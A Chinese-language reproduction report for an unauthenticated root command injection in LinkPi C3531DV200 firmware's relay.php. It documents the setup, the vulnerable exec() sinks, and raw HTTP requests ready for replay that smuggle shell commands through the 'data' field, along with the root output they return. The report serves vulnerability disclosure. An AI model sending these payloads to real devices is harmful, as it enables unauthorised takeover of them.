# VULN-relay-ctx-cmdinj-multi —— LinkPi C3531DV200 20260930 `relay.php` 多方法未认证命令注入（每个方法独立 sink：`systemNetTest` 等）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi C3531DV200（HiSilicon HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`）
- 组件：`/link/webflex/link/relay.php` + `link/ctx/system.php`、`link/ctx/conf.php` 等（与 ENC1 字节一致）
- 根因：
  - `relay.php` 未鉴权即派发 `Link\Api\<class>::<func>`。
  - 同一下派发器下多个方法各自把请求字段拼进 `exec()`：代表 sink `System::systemNetTest` → `exec('ping '.$param.' -c1 -W 1', $output)`（system.php:86/88）；另有 `Conf::updateTimezoneConf`（`exec("cp .../zoneinfo/".$area."/".$city." /etc/localtime")`）、`Conf::setFlipValue`（`exec("fw_setenv flip ".$flip)`）、`System::formatDisk`、`System::tailscale` 等。
- 触发：未认证 `POST /link/relay.php` `class=system` `func=systemNetTest`，`data=127.0.0.1 -c1 -W 1; id > /link/config/net_<x>.txt; ...`。
- 可观察现象（实测）：
  - `systemNetTest` 返回含 ping 输出的 `data` 数组；`GET /config/net_b2c2aa2f.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`（86 帧，sha256 `1cb0e714845058be83fc8dfb1702c76e3cf616b457e6b42320c1c9385de15e11`）、`poc/VULN-relay-ctx-cmdinj-multi.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 口径：与 `VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-saveconfigfile-filewrite-rce` 相同——同一个未认证入口（relay.php，CVE-2026-155911 入口）下，每个方法各自是一个独立 sink（不同函数、不同 exec 调用点、不同入参字段）。按协调者要求合并为 1 条条目；除特别注明外均在容器内实测（`POST /link/relay.php` 注入 `id > /link/config/<probe>` → `GET /config/<probe>` 200 `uid=0(root)`）。
- 完整同类方法表见同源 ENC1 报告 §2（注意 ENC1 的表格列出大量 `Conf`/`System` 方法；C3531DV200 的 webflex 与该报告所用的 199 版本在方法面上与 ENC1 字节一致，本轮只重测了代表 sink）。
- 需要的运行状态：仅 nginx + php-fpm（镜像已起），无需 daemon/重启。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-c3531dv200-20260930.zip`（125,638,743 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-c3531dv200-20260930.zip`，
  Last-Modified 2026-10-10 07:39:28 GMT）
  - zip sha256：`4f09bc678dfe2854eb88203683e063e550e9bdc9e30960c81f6abbce5c44c012`
  - zip 内：`rootfs.ext4`（337,222,208 字节，**Android sparse v1.0**，sha256 `e8987ed98700f16595201f18bc292dce6240d8cc743bd96bfea588f940718d47`）、
    `kernel`、`u-boot.bin`、`config`、`logo.bin/jpg`、`lcd.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=hi3531dv200`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `b4430f8cabf3956bd38a56f6f740affb39d7300266c91ce49778346442ce0455`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 4944 个文件。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 / ENC1V2 20260930 逐字节一致；
    `/usr/nginx/conf`（24 个文件）逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`。
  - 与 ENC1 20260930 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）与 2 个 `.swp` 外一致；`/link/bin` 少 `Monitor`、多 `Scriptor` 与 `gdb`；
    BusyBox 为 **v1.30.1**（ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，AHD01 为 1.34.1）；
    PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-c3531dv200:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（aarch64，glibc 2.29，`/lib/ld-linux-aarch64.so.1`，`/lib64/libc-2.29.so`）；
    动态链接的厂商二进制（busybox、`/link/bin/*`）在本 linux/arm64 容器原生运行；静态的厂商 php-fpm 与 nginx
    在本机 Apple-silicon VM CPU 上原生执行会 SIGILL，改用 `qemu-aarch64-static` 运行（`/usr/nginx/sbin/nginx`
    是包装脚本，把调用转给 `nginx.bin` + qemu，以覆盖 php-fpm 触发的 `nginx -s reload`）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.30.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：aarch64（aarch64-himix200-linux-gcc），glibc 2.29；ENC1 为 ARM32 uClibc。
  2. 机型配置：`group.json` `type`=C3531DV200；`hardware.json` `fac`/`model`=C3531DV200、`chip`=HI3531DV200、
     `function.remote`=false、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio25_1`、
     `mux`=`himm 0x010FF0048 0x1000`、`index`=201（ENC1 为 `himm` 型）；`config.json` 64.9K（多路 SDI/HDMI 输入）。
  3. `/link/bin/Monitor` 不存在（`app.sh` 的 `mk_mon_monitor()` 排除 chip=HI3531DV200）→ `/RPC6` 无后端；
     JSON-RPC 空指针条目改用 `/RPC2`→`/link/bin/NetManager`（同一 `JsonRPCServer` 实现）。
  4. BusyBox v1.30.1（ENC1 为 1.20.2）→ `tar` 拒绝符号链接成员，影响 `uploadPatch.php` 的 tar 解包。
  5. 本轮 21 条 VULN 迁移结果见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_c3531dv200_20260930 linkpi-c3531dv200:20260930
PORT=$(docker port linkpi_c3531dv200_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-ctx-cmdinj-multi.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-ctx-cmdinj-multi \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/net_b2c2aa2f.txt` | 404 | 153 |
| 38 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/net_b2c2aa2f.txt` | 200 | 51 |
| 63 | `GET /config/net_src_672e96e7.txt` | 200 | 2550 |
| 79 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9cbe271abbdc2e84eef5cf2
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d2b78bd189e5821ff9f565da2682e4eb; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/net_<hex>.txt` → 404

```http
GET /config/net_b2c2aa2f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9cbe271abbdc2e84eef5cf2
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/systemNetTest`，`data` 拼 `; id > …; cat /proc/net/tcp > …; #`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 155
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b9cbe271abbdc2e84eef5cf2
Connection: close

{"url": "system/systemNetTest", "data": "127.0.0.1 -c1 -W 1; id > /link/config/net_b2c2aa2f.txt; cat /proc/net/tcp > /link/config/net_src_672e96e7.txt; #"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=b9575a97fad88968480e1f098f6f3804; path=/

{
    "data": [
        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",
        "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.043 ms",
        "",
        "--- 127.0.0.1 ping statistics ---",
        "1 packets transmitted, 1 packets received, 0% packet loss",
        "round-trip min\/avg\/max = 0.043\/0.043\/0.043 ms"
  …
```

### 第 4 步：读回：`GET /config/net_<hex>.txt` → `uid=0(root)`

```http
GET /config/net_b2c2aa2f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9cbe271abbdc2e84eef5cf2
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：`GET /config/net_src_<hex>.txt`

```http
GET /config/net_src_672e96e7.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9cbe271abbdc2e84eef5cf2
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 150011AC:0050 0141A8C0:94E1 01 00000000:00000000 00:00000000 00000000     0        0 453846544 1 00000000e48a3d0a 20 4 30 10 -1
  11: 0100007F:2328 0100007F:87D0 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-ctx-cmdinj-multi.pcap`：**86 帧**；sha256 `1cb0e714845058be83fc8dfb1702c76e3cf616b457e6b42320c1c9385de15e11`
- nonce：`RV-b9cbe271abbdc2e84eef5cf2`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57570`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/net_b2c2aa2f.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php system/systemNetTest (data='127.0.0.1 -c1 -W 1; id > /link/config/net_b2c2aa2f.txt; cat /proc/net/'): HTTP 200 body[:100]='{\n    "data": [\n        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",\n        "64 bytes from 127.0.0.'` |
| PASS | `verify: GET /config/net_b2c2aa2f.txt -> uid=0(root) (exec('ping '.$param.' -c1 -W 1')): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.21', 80, '192.168.65.1', 38113), ('172.17.0.21', 80, '192.168.65.1', 30368)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 表内每个同类方法未在 C3531DV200 上逐条重跑（ENS 代码一致，复用 ENC1 的逐条实测记录）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
